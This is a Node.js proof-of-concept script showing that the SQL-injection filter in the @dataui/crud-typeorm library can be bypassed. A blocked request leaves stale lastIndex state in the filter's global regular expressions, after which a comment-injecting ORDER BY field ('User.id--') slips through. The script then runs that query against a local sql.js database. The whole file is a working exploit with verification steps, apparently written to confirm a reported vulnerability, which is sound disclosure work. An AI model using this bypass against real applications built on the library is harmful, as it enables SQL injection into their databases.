"use strict";

require("reflect-metadata");

const assert = require("node:assert/strict");
const { EntitySchema, DataSource } = require("typeorm");
const { TypeOrmCrudService } = require("@dataui/crud-typeorm");

const UserSchema = new EntitySchema({
  name: "User",
  tableName: "users",
  columns: {
    id: {
      type: Number,
      primary: true,
      generated: true,
    },
    name: {
      type: String,
    },
    role: {
      type: String,
    },
  },
});

class UsersService extends TypeOrmCrudService {}

function makeParsed(sort) {
  return {
    fields: [],
    paramsFilter: [],
    authPersist: {},
    search: {},
    filter: [],
    or: [],
    join: [],
    sort,
    limit: undefined,
    offset: undefined,
    page: undefined,
    cache: undefined,
    includeDeleted: 0,
    classTransformOptions: {},
  };
}

function makeOptions() {
  return {
    query: {
      allow: [],
      exclude: [],
      persist: [],
      join: {},
      sort: [],
      limit: undefined,
      maxLimit: undefined,
      cache: false,
      alwaysPaginate: false,
      softDelete: false,
    },
    routes: {},
    params: {},
    operators: {},
  };
}

async function buildSql(service, field, order = "ASC") {
  const parsed = makeParsed([{ field, order }]);
  const builder = await service.createBuilder(parsed, makeOptions());
  return builder.getSql();
}

async function main() {
  console.log("Loaded @dataui/crud-typeorm from: ./node_modules/@dataui/crud-typeorm\n");

  const dataSource = new DataSource({
    type: "sqljs",
    autoSave: false,
    synchronize: true,
    logging: false,
    entities: [UserSchema],
  });

  await dataSource.initialize();
  const repo = dataSource.getRepository("User");
  await repo.save([
    { name: "alice", role: "admin" },
    { name: "bob", role: "user" },
  ]);

  const service = new UsersService(repo);

  console.log("[1] normal sort field");
  const normalSql = await buildSql(service, "name", "ASC");
  console.log(normalSql);
  assert.match(normalSql, /ORDER BY/i);
  assert.match(normalSql, /name/i);

  console.log("\n[2] direct attack is blocked by sqlInjectionRegEx");
  await assert.rejects(
    () => buildSql(service, "User.id--", "ASC"),
    /SQL injection detected/
  );
  console.log("blocked: User.id--");

  console.log("\n[3] poison the reusable global RegExp state");
  await assert.rejects(
    () => buildSql(service, "aaaaaaaaaaaaaaaaaaaaaaaa--", "ASC"),
    /SQL injection detected/
  );
  const firstRule = service.sqlInjectionRegEx[0];
  console.log(`first regex lastIndex after blocked request: ${firstRule.lastIndex}`);
  assert.ok(firstRule.lastIndex > "User.id--".length);

  console.log("\n[4] bypass with a shorter payload in the same service instance");
  const bypassSql = await buildSql(service, "User.id--", "ASC");
  console.log(bypassSql);
  assert.match(bypassSql, /ORDER BY/i);
  assert.match(bypassSql, /--/);

  console.log("\n[5] execute the bypassed query against the local sql.js database");
  const rows = await repo
    .createQueryBuilder("User")
    .orderBy("User.id--", "ASC")
    .getMany();
  console.log(`rows returned: ${rows.length}`);
  assert.equal(rows.length, 2);

  await dataSource.destroy();
  console.log("\nVERIFIED: @dataui/crud-typeorm accepts the injected ORDER BY after the global RegExp state bypass.");
}

main().catch((error) => {
  console.error("\nVerification failed.");
  console.error(error && error.stack ? error.stack : error);
  process.exitCode = 1;
});
